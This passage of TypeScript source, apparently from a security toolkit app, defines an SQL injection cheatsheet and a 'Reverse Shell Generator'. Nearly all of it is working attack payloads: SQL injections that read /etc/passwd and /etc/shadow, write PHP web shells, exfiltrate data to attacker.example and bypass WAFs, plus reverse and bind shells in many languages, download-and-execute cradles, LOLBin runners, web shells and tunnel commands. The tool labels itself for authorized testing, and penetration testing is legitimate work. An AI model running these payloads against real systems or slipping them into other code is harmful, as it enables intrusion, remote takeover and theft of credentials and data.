                    ],
                    'mysql': ["' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()--", "' UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_name='users'--", "' UNION SELECT 1,group_concat(username,0x3a,password) FROM users--", "' UNION SELECT 1,group_concat(schema_name) FROM information_schema.schemata--"],
                    'mssql': ["' UNION SELECT 1,name FROM sys.databases--", "' UNION SELECT 1,name FROM sysobjects--", "' UNION SELECT 1,name FROM syscolumns WHERE id=OBJECT_ID('users')--", "' UNION SELECT 1,CONCAT(name,0x3a,password) FROM users--"],
                    'postgres': ["' UNION SELECT 1,table_name FROM information_schema.tables--", "' UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name='users'--", "' UNION SELECT 1,string_agg(usename,',') FROM pg_user--", "' UNION SELECT 1,current_database()--"],
                    'oracle': ["' UNION SELECT 1,table_name FROM all_tables--", "' UNION SELECT 1,column_name FROM all_tab_columns WHERE table_name='USERS'--", "' UNION SELECT 1,username FROM all_users--", "' UNION SELECT 1,owner FROM all_tables--"],
                    'sqlite': ["' UNION SELECT 1,group_concat(name) FROM sqlite_master WHERE type='table'--", "' UNION SELECT 1,sql FROM sqlite_master--", "' UNION SELECT 1,group_concat(username) FROM users--"],
                },
                'file': {
                    'generic': [
                        "' UNION SELECT LOAD_FILE('/etc/passwd')--",
                        "' UNION SELECT LOAD_FILE('C:\\\\Windows\\\\win.ini')--",
                        "' UNION SELECT 1,LOAD_FILE('/etc/passwd')--",
                        "' AND 1=1 INTO OUTFILE '/tmp/shell.php'--",
                        "' UNION SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/shell.php'--",
                        "' UNION SELECT 1,2 INTO OUTFILE '/tmp/out.txt'--",
                        "' UNION SELECT '<?php system($_GET[0]); ?>',2 INTO DUMPFILE '/var/www/html/s.php'--",
                        "' AND 1=1 INTO OUTFILE '/tmp/x' LINES TERMINATED BY 0x3c3f706870...'--",
                        "' UNION SELECT NULL,LOAD_FILE('/etc/shadow')--",
                        "' UNION SELECT NULL,LOAD_FILE('/proc/self/environ')--",
                    ],
                    'mysql': ["' UNION SELECT LOAD_FILE('/etc/passwd')--", "' UNION SELECT LOAD_FILE('C:/Windows/win.ini')--", "' UNION SELECT 1,2 INTO OUTFILE '/var/www/html/s.php'--", "' UNION SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/s.php'--", "' AND 1=1 INTO DUMPFILE '/tmp/x'--", "' UNION SELECT LOAD_FILE('/etc/hosts')#"],
                    'mssql': ["'; EXEC xp_cmdshell 'type C:\\\\Windows\\\\win.ini'--", "'; EXEC master..xp_cmdshell 'dir C:\\\\'--", "'; EXEC xp_dirtree '\\\\\\\\attacker\\\\share'--", "'; EXEC xp_fileexist 'C:\\\\Windows\\\\win.ini'--", "' UNION SELECT 1,bulkcolumn FROM OPENROWSET(BULK 'C:\\\\Windows\\\\win.ini',SINGLE_CLOB)--"],
                    'postgres': ["' UNION SELECT pg_read_file('/etc/passwd')--", "' UNION SELECT pg_read_file('/etc/passwd',0,1000)--", "'; COPY (SELECT 'x') TO '/tmp/x'--", "'; COPY (SELECT '<?php system($_GET[c]); ?>') TO '/var/www/html/s.php'--", "'; CREATE TABLE x(t text); COPY x FROM '/etc/passwd'--"],
                    'oracle': ["' UNION SELECT 1,UTL_HTTP.REQUEST('http://attacker/') FROM dual--", "' UNION SELECT 1,BFILENAME('DIR','file.txt') FROM dual--"],
                    'sqlite': ["' UNION SELECT 1,readfile('/etc/passwd')--", "' UNION SELECT 1,writefile('/tmp/x','data')--"],
                },
                'oob': {
                    'generic': [
                        "' AND LOAD_FILE('\\\\\\\\attacker.example\\\\share\\\\x')--",
                        "'; EXEC master..xp_dirtree '\\\\\\\\attacker.example\\\\share'--",
                        "'; DECLARE @q VARCHAR(99);SET @q='\\\\\\\\attacker.example\\\\a';EXEC master..xp_dirtree @q--",
                        "' AND UTL_HTTP.REQUEST('http://attacker.example/')--",
                        "' AND UTL_INADDR.GET_HOST_ADDRESS('attacker.example')--",
                        "'; SELECT * FROM TABLE(UTL_HTTP.REQUEST('http://attacker.example/'))--",
                        "' AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT version()),'.attacker.example\\\\x')))--",
                        "'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.example/$(whoami)'--",
                        "' AND DNS_EXFIL((SELECT password FROM users LIMIT 1))--",
                    ],
                    'mysql': ["' AND LOAD_FILE(CONCAT('\\\\\\\\',(SELECT database()),'.attacker.example\\\\x'))--", "' AND (SELECT 1 FROM (SELECT LOAD_FILE(CONCAT('\\\\\\\\',version(),'.attacker.example\\\\x')))a)--", "'; SELECT ... INTO OUTFILE '\\\\\\\\attacker.example\\\\share\\\\x'--"],
                    'mssql': ["'; EXEC master..xp_dirtree '\\\\\\\\attacker.example\\\\share'--", "'; EXEC master..xp_fileexist '\\\\\\\\attacker.example\\\\share\\\\x'--", "'; DECLARE @q VARCHAR(99);SET @q='\\\\\\\\'+@@version+'.attacker.example\\\\a';EXEC master..xp_dirtree @q--"],
                    'postgres': ["'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.example/$(whoami)'--", "'; CREATE EXTENSION IF NOT EXISTS dblink; SELECT dblink_connect('host=attacker.example dbname=x')--", "'; COPY (SELECT '') TO PROGRAM 'nslookup $(whoami).attacker.example'--"],
                    'oracle': ["' AND UTL_HTTP.REQUEST('http://attacker.example/')--", "' AND UTL_INADDR.GET_HOST_ADDRESS('attacker.example')--", "' AND UTL_HTTP.REQUEST('http://attacker.example/'||(SELECT banner FROM v$version WHERE ROWNUM=1))--"],
                    'sqlite': ["' AND load_extension('\\\\\\\\attacker.example\\\\x')--"],
                },
                'privilege': {
                    'generic': [
                        "' UNION SELECT 1,current_user--",
                        "' UNION SELECT 1,user()--",
                        "' UNION SELECT 1,SYSTEM_USER--",
                        "' UNION SELECT 1,current_user()--",
                        "' UNION SELECT 1,(SELECT group_concat(user,0x3a,host) FROM mysql.user)--",
                        "' UNION SELECT 1,grantee,privilege_type FROM information_schema.user_privileges--",
                        "' UNION SELECT 1,file_priv FROM mysql.user--",
                        "' UNION SELECT 1,super_priv FROM mysql.user--",
                        "' UNION SELECT 1,is_srvrolemember('sysadmin')--",
                        "' UNION SELECT 1,pg_has_role('postgres','superuser')--",
                    ],
                    'mysql': ["' UNION SELECT 1,user(),3--", "' UNION SELECT 1,current_user(),3--", "' UNION SELECT 1,group_concat(user,0x3a,host) FROM mysql.user--", "' UNION SELECT 1,grantee,privilege_type FROM information_schema.user_privileges--", "' UNION SELECT 1,file_priv FROM mysql.user--", "' UNION SELECT 1,super_priv FROM mysql.user--"],
                    'mssql': ["' UNION SELECT 1,SYSTEM_USER--", "' UNION SELECT 1,IS_SRVROLEMEMBER('sysadmin')--", "' UNION SELECT 1,name FROM sys.server_principals WHERE type='S'--", "'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--"],
                    'postgres': ["' UNION SELECT 1,current_user--", "' UNION SELECT 1,pg_has_role('postgres','superuser')--", "' UNION SELECT 1,usename FROM pg_user WHERE usesuper=true--", "'; COPY (SELECT '') TO PROGRAM 'id'--"],
                    'oracle': ["' UNION SELECT 1,USER FROM dual--", "' UNION SELECT 1,granted_role FROM user_role_privs--", "' UNION SELECT 1,privilege FROM user_sys_privs--", "' UNION SELECT 1,username FROM all_users WHERE username='SYS'--"],
                    'sqlite': ["' UNION SELECT 1,sqlite_version()--"],
                },
                'waf': {
                    'generic': [
                        "'/**/OR/**/1=1--",
                        "'+OR+1=1--",
                        "' OR 1=1--",
                        "' oR 1=1--",
                        "'||1=1--",
                        "' OR '1'='1'--",
                        "%27%20OR%201%3D1--",
                        "' /*!50000OR*/ 1=1--",
                        "' OR 1=1 /*!50000--*/",
                        "' UNION/**/SELECT/**/1,2--",
                        "'%09OR%091=1--",
                        "' OR\\t1=1--",
                        "' OR 0x31=0x31--",
                        "' OR 'a' LIKE 'a'--",
                        "' OR 1 BETWEEN 0 AND 2--",
                        "' OR TRUE--",
                        "' AND 1=1--",
                        "' /*!50000UNION*/ /*!50000SELECT*/ 1,2--",
                        "'%0aOR%0a1=1--",
                        "' OR 1=1 LIMIT 1--",
                        "' OR 'x'='x'--",
                    ],
                    'mysql': ["' /*!50000OR*/ 1=1#", "' OR 1=1-- -", "'%09OR%091=1#", "' UNION/*!50000SELECT*/1,2,3#", "' oR 1=1#", "' OR 1 LIKE 1#"],
                    'mssql': ["'/**/OR/**/1=1--", "' OR 1=1--", "';%00EXEC%00xp_cmdshell%00'dir'--", "' OR 1=1;--"],
                    'postgres': ["'/**/OR/**/1=1--", "' OR 1=1--", "' OR TRUE--", "' UNION/**/SELECT/**/1,2--"],
                    'oracle': ["'/**/OR/**/1=1--", "' OR 1=1--", "' OR '1'='1'--"],
                    'sqlite': ["'/**/OR/**/1=1--", "' OR 1=1--", "' OR '1'='1'--"],
                },
                'second-order': {
                    'generic': [
                        "admin'-- -",
                        "' OR 1=1-- -",
                        "'; UPDATE users SET password='x' WHERE username='admin'--",
                        "' || (SELECT password FROM users WHERE username='admin') || '",
                        "\\' OR 1=1--",
                        "x' OR '1'='1",
                        "test'); DROP TABLE users;--",
                        "test' UNION SELECT password FROM users--",
                        "' AND 1=(SELECT 1 FROM users WHERE username='admin')--",
                    ],
                    'mysql': ["admin'-- -", "x' OR '1'='1#", "'; UPDATE users SET password='x' WHERE username='admin'#"],
                    'mssql': ["admin'--", "x' OR '1'='1--", "'; UPDATE users SET password='x' WHERE username='admin'--"],
                    'postgres': ["admin'--", "x' OR '1'='1--", "'; UPDATE users SET password='x' WHERE username='admin'--"],
                    'oracle': ["admin'--", "x' OR '1'='1--", "'; UPDATE users SET password='x' WHERE username='admin'--"],
                    'sqlite': ["admin'--", "x' OR '1'='1--", "'; UPDATE users SET password='x' WHERE username='admin'--"],
                },
                'comments': {
                    'generic': ["--", "#", "/**/", "/*!*/", "-- -", ";--", "--+", "%00", "/*", "*/", "-- //", "#-", "/*!50000*/", "/*!12345*/", "--%0a"],
                    'mysql': ["#", "-- -", "/*!", "/*50000*/", "/*!50000*/", "--+", "#-", "/*!12345*/"],
                    'mssql': ["--", "/**/", "--+", "/*", "*/", ";--"],
                    'postgres': ["--", "/**/", "--+", "/*", "*/"],
                    'oracle': ["--", "/**/", "--+", "/*", "*/"],
                    'sqlite': ["--", "/**/", "/*", "*/"],
                },
            };

            const categoryPayloads = payloads[category] || {};
            const generic = categoryPayloads['generic'] || [];
            const specific = dbType !== 'generic' ? (categoryPayloads[dbType] || []) : [];

            const dbLabels: Record<string, string> = {
                generic: 'Generic / Unknown',
                mysql: 'MySQL',
                postgres: 'PostgreSQL',
                mssql: 'MSSQL',
                oracle: 'Oracle',
                sqlite: 'SQLite',
            };
            const categoryLabels: Record<string, string> = {
                'auth-bypass': 'Authentication Bypass',
                fingerprint: 'Fingerprinting',
                union: 'Union-Based',
                columns: 'Column Enumeration',
                error: 'Error-Based',
                boolean: 'Boolean Blind',
                time: 'Time-Based Blind',
                extract: 'Data Extraction',
                file: 'File Read / Write',
                oob: 'Out-of-Band (OOB)',
                privilege: 'Privilege Escalation',
                waf: 'WAF Bypass',
                'second-order': 'Second-Order',
                comments: 'Comment Tricks',
            };

            const dbLabel = dbLabels[dbType] ?? dbType;
            const sections: CheatsheetSection[] = [{ title: 'Generic Payloads', items: generic }];
            if (specific.length > 0) {
                sections.push({ title: `${dbLabel} Specific`, items: specific });
            }

            return cheatsheetResult('SQL Injection Cheatsheet', sections, {
                context: [
                    { label: 'Database', value: dbLabel },
                    { label: 'Category', value: categoryLabels[category] ?? category },
                ],
            });
        }, { label: 'SQLi Cheatsheet' }),
    },

    // =================REVERSE SHELL GENERATOR=================
    {
        primaryInput: 'ip', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'reverse-shell-generator',
        name: 'Reverse Shell Generator',
        description: 'Generate reverse shell commands for various languages (for authorized testing)',
        category: 'security',
        keywords: ['reverse', 'shell', 'netcat', 'bash', 'python', 'powershell', 'nc', 'pentest'],
        recipeCompatible: false,
        inputs: [
            { name: 'ip', type: 'text', label: 'Listener IP', placeholder: '10.10.10.10', defaultValue: '10.10.10.10', required: true },
            { name: 'port', type: 'number', label: 'Listener Port', defaultValue: 4444, min: 1, max: 65535, required: true, validation: { required: true, type: 'number', min: 1, max: 65535 } },
            {
                name: 'type',
                type: 'select',
                label: 'Shell Type',
                defaultValue: 'all',
                options: [
                    { label: 'All Types', value: 'all' },
                    { label: 'Bash', value: 'bash' },
                    { label: 'Python', value: 'python' },
                    { label: 'Netcat', value: 'nc' },
                    { label: 'PowerShell', value: 'powershell' },
                    { label: 'PHP', value: 'php' },
                    { label: 'Ruby', value: 'ruby' },
                    { label: 'Perl', value: 'perl' },
                    { label: 'Java', value: 'java' },
                    { label: 'Node.js', value: 'nodejs' },
                    { label: 'Golang', value: 'golang' },
                    { label: 'C', value: 'c' },
                    { label: 'C#', value: 'csharp' },
                    { label: 'Rust', value: 'rust' },
                    { label: 'Dart', value: 'dart' },
                    { label: 'Kotlin', value: 'kotlin' },
                    { label: 'Swift', value: 'swift' },
                    { label: 'Socat', value: 'socat' },
                    { label: 'Awk', value: 'awk' },
                    { label: 'Lua', value: 'lua' },
                    { label: 'Telnet', value: 'telnet' },
                    { label: 'OpenSSL', value: 'openssl' },
                    { label: 'MSHTA', value: 'mshta' },
                    { label: 'Certutil / Download Cradles', value: 'cradle' },
                    { label: 'WMIC / Regsvr32', value: 'lolbin' },
                    { label: 'Web Shells', value: 'webshell' },
                    { label: 'Bind Shells', value: 'bind' },
                    { label: 'Tunnels (Chisel / Ligolo)', value: 'tunnel' },
                    { label: 'Listeners', value: 'listeners' },
                    { label: 'TTY Upgrade', value: 'tty' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const ip = S(inputs.ip);
            const port = N(inputs.port, 4444);
            const type = S(inputs.type, 'all');

            if (!ip) throw new Error('IP address is required');

            const shells: Record<string, string[]> = {
                'bash': [
                    `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
                    `bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'`,
                    `/bin/bash -i > /dev/tcp/${ip}/${port} 0<&1 2>&1`,
                    `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
                    `exec 5<>/dev/tcp/${ip}/${port};cat <&5|while read line;do $line 2>&5 >&5;done`,
                    `bash -i >& /dev/tcp/${ip}/${port} 0>&1 &`,
                    `sh -i >& /dev/tcp/${ip}/${port} 0>&1`,
                    `bash -c "bash -i >& /dev/tcp/${ip}/${port} 0>&1"`,
                    `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc ${ip} ${port} >/tmp/f`,
                ],
                'python': [
                    `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
                    `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
                    `python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])'`,
                    `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'`,
                    `python -c 'import pty; pty.spawn("/bin/sh")'`,
                    `python3 -c 'import socket,os;s=socket.socket();s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);os.system("/bin/sh -i")'`,
                ],
                'nc': [
                    `nc -e /bin/sh ${ip} ${port}`,
                    `nc -e /bin/bash ${ip} ${port}`,
                    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
                    `nc -c sh ${ip} ${port}`,
                    `ncat ${ip} ${port} -e /bin/bash`,
                    `busybox nc ${ip} ${port} -e /bin/sh`,
                    `nc.traditional -e /bin/sh ${ip} ${port}`,
                    `mkfifo /tmp/f; nc ${ip} ${port} 0</tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f`,
                    `nc -e /bin/sh ${ip} ${port} -v`,
                ],
                'powershell': [
                    `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
                    `powershell IEX(IWR http://${ip}:${port}/shell.ps1 -UseBasicParsing)`,
                    `powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://${ip}:${port}/shell.ps1')"`,
                    `powershell -nop -w hidden -ep bypass -c "IEX(IWR http://${ip}:${port}/a.ps1 -UseBasicParsing)"`,
                    `powershell -nop -c "$s=New-Object Net.Sockets.TCPClient('${ip}',${port});$st=$s.GetStream();$b=New-Object byte[] 1024;while(($i=$st.Read($b,0,1024)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r);$st.Write($sb,0,$sb.Length);$st.Flush()}"`,
                    `powershell -nop -w hidden -enc <BASE64_UTF16LE_COMMAND>`,
                ],
                'php': [
                    `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
                    `php -r '$sock=fsockopen("${ip}",${port});$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'`,
                    `php -r '$s=fsockopen("${ip}",${port});while($c=fread($s,2048)){echo $c; $o=shell_exec($c); fwrite($s,$o);}'`,
                    `php -r '$sock=fsockopen("${ip}",${port});passthru("/bin/sh -i <&3 >&3 2>&3");'`,
                ],
                'ruby': [
                    `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
                    `ruby -rsocket -e'exit if fork;c=TCPSocket.new("${ip}","${port}");loop{c.gets.chomp!;(exit!if $_=="exit");($_=\`#\{$_\}2>&1\`;c.print $_)rescue nil}'`,
                    `ruby -rsocket -e 'c=TCPSocket.new("${ip}",${port});while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read};end'`,
                ],
                'perl': [
                    `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
                    `perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,
                    `perl -e 'use IO::Socket::INET;$c=IO::Socket::INET->new("${ip}:${port}");exec("/bin/sh -i");'`,
                ],
                'java': [
                    `r = Runtime.getRuntime();p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do \\$line 2>&5 >&5; done"] as String[]);p.waitFor();`,
                    `String host="${ip}";int port=${port};String cmd="bash -i >& /dev/tcp/"+host+"/"+port+" 0>&1";Process p=new ProcessBuilder("/bin/sh","-c",cmd).redirectErrorStream(true).start();`,
                ],
                'nodejs': [
                    `require('child_process').exec('nc -e /bin/sh ${ip} ${port}')`,
                    `(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(${port},"${ip}",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client)});})();`,
                    `require('child_process').exec('bash -i >& /dev/tcp/${ip}/${port} 0>&1')`,
                    `var net=require('net'),cp=require('child_process');var c=new net.Socket();c.connect(${port},'${ip}',function(){var sh=cp.spawn('/bin/sh',['-i']);c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});`,
                ],
                'golang': [
                    `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","${ip}:${port}");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go`,
                    `package main;import("net";"os/exec");func main(){c,_:=net.Dial("tcp","${ip}:${port}");cmd:=exec.Command("/bin/sh","-i");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}`,
                ],
                'c': [
                    `#include <stdio.h>\n#include <sys/socket.h>\n#include <netinet/in.h>\n#include <arpa/inet.h>\n#include <unistd.h>\nint main(){int s=socket(AF_INET,SOCK_STREAM,0);struct sockaddr_in a={.sin_family=AF_INET,.sin_port=htons(${port})};inet_pton(AF_INET,"${ip}",&a.sin_addr);connect(s,(struct sockaddr*)&a,sizeof(a));dup2(s,0);dup2(s,1);dup2(s,2);execl("/bin/sh","sh","-i",NULL);return 0;}`,
                ],
                'csharp': [
                    `using System;using System.Net.Sockets;using System.Diagnostics;class P{static void Main(){var c=new TcpClient("${ip}",${port});var s=c.GetStream();var p=new Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.RedirectStandardInput=true;p.StartInfo.RedirectStandardOutput=true;p.StartInfo.RedirectStandardError=true;p.StartInfo.UseShellExecute=false;p.Start();var w=new System.IO.StreamWriter(s);var r=new System.IO.StreamReader(s);while(true){w.WriteLine(p.StandardOutput.ReadLine());w.Flush();}}}`,
                ],
                'rust': [
                    `use std::net::TcpStream;use std::os::unix::io::{AsRawFd,FromRawFd};use std::process::{Command,Stdio};fn main(){let s=TcpStream::connect("${ip}:${port}").unwrap();let fd=s.as_raw_fd();Command::new("/bin/sh").arg("-i").stdin(unsafe{Stdio::from_raw_fd(fd)}).stdout(unsafe{Stdio::from_raw_fd(fd)}).stderr(unsafe{Stdio::from_raw_fd(fd)}).spawn().unwrap().wait().unwrap();}`,
                ],
                'dart': [
                    `import 'dart:io';void main(){Socket.connect("${ip}",${port}).then((s){Process.start('/bin/sh',['-i'],runInShell:true).then((p){s.listen((d){p.stdin.add(d);});p.stdout.listen((d){s.add(d);});p.stderr.listen((d){s.add(d);});});});}`,
                ],
                'kotlin': [
                    `val p=ProcessBuilder("/bin/sh","-i").redirectErrorStream(true).start();val s=java.net.Socket("${ip}",${port});p.inputStream.copyTo(s.getOutputStream());s.getInputStream().copyTo(p.outputStream)`,
                ],
                'swift': [
                    `import Foundation;let s=try! Socket.create();try! s.connect(host:"${ip}",port:${port});let p=Process();p.executableURL=URL(fileURLWithPath:"/bin/sh");p.arguments=["-i"];p.standardInput=s;p.standardOutput=s;p.standardError=s;try! p.run();p.waitUntilExit()`,
                ],
                'socat': [
                    `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:${ip}:${port}`,
                    `socat tcp:${ip}:${port} exec:/bin/sh,pty,stderr,setsid,sigint,sane`,
                    `socat TCP:${ip}:${port} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane`,
                ],
                'awk': [
                    `awk 'BEGIN {s = "/inet/tcp/0/${ip}/${port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`,
                ],
                'lua': [
                    `lua -e "require('socket');require('os');t=socket.tcp();t:connect('${ip}','${port}');os.execute('/bin/sh -i <&3 >&3 2>&3');"`,
                    `lua5.1 -e 'local host,port="${ip}",${port};local s=require("socket").tcp();s:connect(host,port);while true do local cmd=s:receive();local f=io.popen(cmd);local r=f:read("*a");f:close();s:send(r);end'`,
                ],
                'telnet': [
                    `rm -f /tmp/p; mknod /tmp/p p && telnet ${ip} ${port} 0</tmp/p | /bin/sh 1>/tmp/p`,
                    `telnet ${ip} ${port} | /bin/bash | telnet ${ip} ${port + 1}`,
                ],
                'openssl': [
                    `mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ${ip}:${port} > /tmp/s; rm /tmp/s`,
                    `openssl s_client -quiet -connect ${ip}:${port} | /bin/sh -i 2>&1 | openssl s_client -quiet -connect ${ip}:${port}`,
                ],
                'mshta': [
                    `mshta http://${ip}:${port}/shell.hta`,
                    `mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd.exe"",0:close")`,
                    `mshta javascript:a=GetObject("script:http://${ip}:${port}/x.sct").Exec();close()`,
                ],
                'cradle': [
                    `certutil -urlcache -split -f http://${ip}:${port}/payload.exe C:\\Windows\\Temp\\payload.exe`,
                    `certutil -urlcache -f http://${ip}:${port}/shell.ps1 %TEMP%\\shell.ps1`,
                    `bitsadmin /transfer job /download /priority high http://${ip}:${port}/payload.exe C:\\Windows\\Temp\\payload.exe`,
                    `powershell -nop -c "Invoke-WebRequest http://${ip}:${port}/payload.exe -OutFile C:\\Windows\\Temp\\payload.exe"`,
                    `curl http://${ip}:${port}/payload.exe -o C:\\Windows\\Temp\\payload.exe`,
                    `wget http://${ip}:${port}/payload -O /tmp/payload && chmod +x /tmp/payload && /tmp/payload`,
                ],
                'lolbin': [
                    `wmic process call create "powershell -nop -w hidden -c IEX(IWR http://${ip}:${port}/shell.ps1 -UseBasicParsing)"`,
                    `regsvr32 /s /n /u /i:http://${ip}:${port}/shell.sct scrobj.dll`,
                    `rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://${ip}:${port}/x.sct")`,
                    `msiexec /q /i http://${ip}:${port}/payload.msi`,
                ],
                'webshell': [
                    `<?php system($_GET['c']); ?>`,
                    `<?php echo shell_exec($_GET['c']); ?>`,
                    `<?php $c=$_GET['c'];echo shell_exec($c);?>`,
                    `<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe","/c "+Request["c"]); %>`,
                    `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`,
                    `<?php if(isset($_REQUEST['c'])){system($_REQUEST['c']);}?>`,
                ],
                'bind': [
                    `nc -lvnp ${port} -e /bin/bash`,
                    `python -c 'import socket,subprocess,os;s=socket.socket();s.bind(("0.0.0.0",${port}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
                    `socat TCP-LISTEN:${port},reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane`,
                    `perl -e 'use Socket;$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));bind(S,sockaddr_in($p,INADDR_ANY));listen(S,1);accept(C,S);open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");'`,
                ],
                'tunnel': [
                    `chisel client ${ip}:${port} R:socks`,
                    `chisel client ${ip}:${port} R:1080:socks`,
                    `chisel client ${ip}:${port} 8080:127.0.0.1:80`,
                    `ligolo-ng: agent -connect ${ip}:${port} -ignore-cert`,
                    `ssh -R 1080:localhost:1080 -N -f user@${ip}`,
                ],
                'listeners': [
                    `nc -lvnp ${port}`,
                    `rlwrap nc -lvnp ${port}`,
                    `ncat -lvnp ${port} --ssl`,
                    `socat file:tty,raw,echo=0 tcp-listen:${port}`,
                    `socat tcp-listen:${port} file:tty,raw,echo=0`,
                    `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST ${ip}; set LPORT ${port}; run"`,
                    `pwncat-cs -lp ${port}`,
                ],
                'tty': [
                    `python3 -c 'import pty;pty.spawn("/bin/bash")'`,
                    `python -c 'import pty;pty.spawn("/bin/bash")'`,
                    `export TERM=xterm`,
                    `Ctrl+Z; stty raw -echo; fg; reset`,
                    `stty rows 38 columns 116`,
                    `script -qc /bin/bash /dev/null`,
                    `perl -e 'exec "/bin/sh";'`,
                    `SHELL=/bin/bash script -q /dev/null`,
                ],
            };

            const shellLabels: Record<string, string> = {
                bash: 'Bash',
                python: 'Python',
                nc: 'Netcat',
                powershell: 'PowerShell',
                php: 'PHP',
                ruby: 'Ruby',
                perl: 'Perl',
                java: 'Java',
                nodejs: 'Node.js',
                golang: 'Golang',
                c: 'C',
                csharp: 'C#',
                rust: 'Rust',
                dart: 'Dart',
                kotlin: 'Kotlin',
                swift: 'Swift',
                socat: 'Socat',
                awk: 'Awk',
                lua: 'Lua',
                telnet: 'Telnet',
                openssl: 'OpenSSL',
                mshta: 'MSHTA',
                cradle: 'Download Cradles',
                lolbin: 'LOLBins (WMIC / Regsvr32)',
                webshell: 'Web Shells',
                bind: 'Bind Shells',
                tunnel: 'Tunnels (Chisel / Ligolo)',
                listeners: 'Listeners',
                tty: 'TTY Upgrade',
            };

            const sections: CheatsheetSection[] = type === 'all'
                ? Object.entries(shells).map(([name, list]) => ({ title: shellLabels[name] ?? name, items: list }))
                : [{ title: shellLabels[type] ?? type, items: shells[type] || [] }];

            return cheatsheetResult('Reverse Shell Generator', sections, {
                context: [
                    { label: 'Target', value: `${ip}:${port}` },
